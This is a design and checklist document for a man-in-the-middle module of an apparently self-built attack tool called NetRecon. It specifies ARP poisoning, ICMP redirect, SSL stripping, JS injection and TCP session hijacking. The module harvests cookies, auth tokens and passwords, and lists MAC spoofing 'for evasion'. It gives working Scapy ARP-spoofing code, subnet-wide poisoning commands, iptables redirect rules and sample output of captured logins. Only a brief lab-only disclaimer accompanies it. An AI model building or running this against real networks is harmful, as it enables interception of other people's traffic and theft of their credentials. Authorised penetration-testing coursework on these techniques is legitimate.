# 🕵️ Module 04 — Man-in-the-Middle (MITM) Attacks

> **Priority**: 🔴 HIGH  
> **Depends on**: `01_architecture.md`, `02_mac_spoofing.md`, `03_packet_sniffing.md`  
> **Files**: `netrecon/modules/arp_spoofer.py`, `netrecon/interceptors/`  
> **Command**: `netrecon mitm`

---

## 🎯 Overview

A comprehensive MITM framework that positions the attacker between a victim and the gateway to intercept, inspect, and optionally modify all traffic. Covers:
- **ARP Poisoning** (Layer 2 MITM — the classic)
- **ICMP Redirect** (Layer 3 routing manipulation)
- **DNS Spoofing** (Layer 7 domain hijacking)
- **SSL Stripping** (HTTPS downgrade to HTTP)
- **HTTP/HTTPS Traffic Injection**
- **TCP Session Hijacking**

---

## ⚠️ Educational Disclaimer

> MITM attacks against unauthorized systems or networks are illegal worldwide.  
> This module is strictly for authorized penetration testing labs and coursework.

---

## 📋 Checklist

### ARP Spoofer (`netrecon/modules/arp_spoofer.py`)
- [x] Class `ARPSpoofer` with:
  - [x] `__init__(target_ip, gateway_ip, interface)`
  - [x] `start()` — begin continuous ARP poisoning loop
  - [x] `stop()` — send correct ARP replies to restore table
  - [x] `_spoof(target_ip, spoof_ip)` — send single poisoned ARP reply
  - [x] `_restore(target_ip, real_ip, real_mac)` — send corrective ARP
- [x] Configurable poison interval (default: 2 seconds)
- [x] Multi-target support: poison multiple victims simultaneously
- [x] Auto-enable IP forwarding (`/proc/sys/net/ipv4/ip_forward = 1`)
- [x] Auto-restore `/proc/sys/net/ipv4/ip_forward` on exit
- [x] Graceful cleanup: restore ARP tables on SIGINT/SIGTERM

### IP Forwarding Manager
- [x] `netrecon/engines/netfilter.py`:
  - [x] `enable_ip_forward()` → write `1` to `/proc/sys/net/ipv4/ip_forward`
  - [x] `disable_ip_forward()` → write `0`
  - [x] `add_iptables_redirect(src_port, dst_port)` — redirect traffic
  - [x] `flush_iptables_nat()` — clean up NAT rules on exit

### Traffic Redirector (`netrecon/interceptors/traffic_redirector.py`)
- [x] Route intercepted HTTP traffic to local mitmproxy port (8080)
- [x] iptables rule: `PREROUTING REDIRECT --to-port 8080`
- [x] iptables rule for HTTPS: `PREROUTING REDIRECT --to-port 8443`
- [x] Cleanup all rules on exit

### MITM HTTP Interceptor (`netrecon/interceptors/http_interceptor.py`)
- [x] Use `mitmproxy` Python API (embedded proxy mode)
- [x] Addon class `HTTPInterceptor(mitm.Addon)`:
  - [x] `request(flow)` — log/modify HTTP requests
  - [x] `response(flow)` — log/modify HTTP responses
- [x] Log: URL, method, headers, request body, response code, response body (truncated)
- [x] Extract: cookies, auth tokens, form POST data
- [x] Optional content injection (inject JS/HTML into responses)
- [x] Save full flows to JSON log in `output/sessions/<id>/http_flows.json`

### HTTPS Interceptor (`netrecon/interceptors/https_interceptor.py`)
- [x] SSL interception via mitmproxy with dynamic cert generation
- [x] Auto-generate root CA and install (requires user action for trust)
- [x] Log TLS handshake info: SNI, cipher, cert chain
- [x] Extract: HTTPS credentials, API tokens, OAuth tokens in headers/body

### SSL Stripper (`netrecon/modules/ssl_stripper.py`)
- [x] Downgrade HTTPS responses to HTTP (modify `Location:` headers, strip `Strict-Transport-Security`)
- [x] Intercept HTTP 301/302 redirects to HTTPS and serve HTTP instead
- [x] Rewrite `https://` to `http://` in HTML response bodies
- [x] Log all downgraded connections
- [x] Detect HSTS-protected domains (skip or warn)

### CLI Commands (`netrecon/commands/mitm.py`)
- [x] `netrecon mitm arp -t 192.168.1.5 -g 192.168.1.1 -i eth0` — ARP MITM
- [x] `netrecon mitm arp -t all -g 192.168.1.1 -i eth0` — poison entire subnet
- [x] `netrecon mitm full -t 192.168.1.5 -g 192.168.1.1 -i eth0` — ARP+intercept+sniff
- [x] `netrecon mitm http -t 192.168.1.5 -g 192.168.1.1 --port 8080` — HTTP intercept
- [x] `netrecon mitm ssl-strip -t 192.168.1.5 -g 192.168.1.1` — SSL strip
- [x] `netrecon mitm icmp-redirect -t 192.168.1.5 -g 192.168.1.1` — ICMP redirect
- [x] `netrecon mitm stop` — clean up all MITM state (restore ARP, clear iptables)
- [x] `netrecon mitm status` — show active MITM sessions

### ICMP Redirect Attack (`netrecon/modules/icmp_redirect.py`)
- [x] Craft ICMP Type 5 Code 1 (redirect for host) packets
- [x] Point victim's routing to attacker machine for target host
- [x] Useful as an alternative to ARP poisoning in some network topologies

### TCP Session Hijacking (`netrecon/modules/tcp_hijacker.py`)
- [x] Monitor TCP streams (via Scapy sniff)
- [x] Identify established TCP sessions (SYN-ACK seen)
- [x] Inject RST packet to terminate specific sessions
- [x] Inject spoofed data packet into existing TCP stream
- [x] Target: Telnet, unencrypted HTTP sessions

### Workflow: Full MITM Attack

```
1. netrecon spoof mac --random (optional evasion)
2. netrecon mitm arp -t <victim> -g <gateway>     ← start poisoning
   → IP forwarding enabled automatically
3. netrecon sniff live -i <iface> -f "host <victim>" ← passive view
4. netrecon mitm http ...                           ← active intercept
   → mitmproxy starts on :8080
   → iptables redirect 80→8080
5. [Monitor HTTP flows in live panel]
6. netrecon mitm stop                               ← cleanup all
```

---

## 🔧 Implementation Notes

### ARP Spoofing Core Logic

```python
from scapy.all import ARP, Ether, send, getmacbyip
import time, threading

class ARPSpoofer:
    def __init__(self, target_ip, gateway_ip, interface):
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.interface = interface
        self.running = False
        self.target_mac = getmacbyip(target_ip)
        self.gateway_mac = getmacbyip(gateway_ip)

    def _spoof(self, target_ip, spoof_ip):
        """Send poisoned ARP reply: "I am spoof_ip, here is my MAC" """
        pkt = ARP(op=2, pdst=target_ip, hwdst=self.target_mac, psrc=spoof_ip)
        send(pkt, verbose=False)

    def _restore(self, target_ip, real_ip, real_mac):
        """Restore correct ARP entry"""
        pkt = ARP(op=2, pdst=target_ip, hwdst=self.target_mac,
                  psrc=real_ip, hwsrc=real_mac)
        send(pkt, verbose=False, count=4)

    def start(self):
        self.running = True
        thread = threading.Thread(target=self._loop, daemon=True)
        thread.start()

    def _loop(self):
        while self.running:
            self._spoof(self.target_ip, self.gateway_ip)   # Poison victim
            self._spoof(self.gateway_ip, self.target_ip)   # Poison gateway
            time.sleep(2)

    def stop(self):
        self.running = False
        self._restore(self.target_ip, self.gateway_ip, self.gateway_mac)
        self._restore(self.gateway_ip, self.target_ip, self.target_mac)
```

---

## 🧪 Tests (`tests/test_arp_spoofer.py`)
- [x] Test ARP packet crafting (correct op, src, dst fields)
- [x] Test restore logic sends corrective packets
- [x] Test `enable_ip_forward` writes correct value
- [x] Test cleanup handler triggered on SIGINT
- [x] Mock `send()` and `getmacbyip()` for unit testing without root

---

## 📊 Expected Output

```
╔══════════════════════════════════════════════════════════╗
║  🕵️  MITM Session Active — NetRecon v2.0                 ║
╠══════════════════════════════════════════════════════════╣
║  Target    : 192.168.1.5 (Samsung Galaxy) [spoofed]     ║
║  Gateway   : 192.168.1.1 (TP-Link Router)               ║
║  Interface : eth0                                        ║
║  IP Forward: ✅ Enabled                                   ║
║  Proxy     : HTTP  :8080 ✅ | HTTPS :8443 ✅              ║
║  Poison Rate: 2s interval | 847 packets sent             ║
╠══════════════════════════════════════════════════════════╣
║  📦 Intercepted Flows: 23                                ║
║  🔑 Credentials Found: 2                                 ║
║     [FTP]  192.168.1.5 → admin:password123              ║
║     [HTTP] 192.168.1.5 → user:secret@login.example.com  ║
╚══════════════════════════════════════════════════════════╝
```
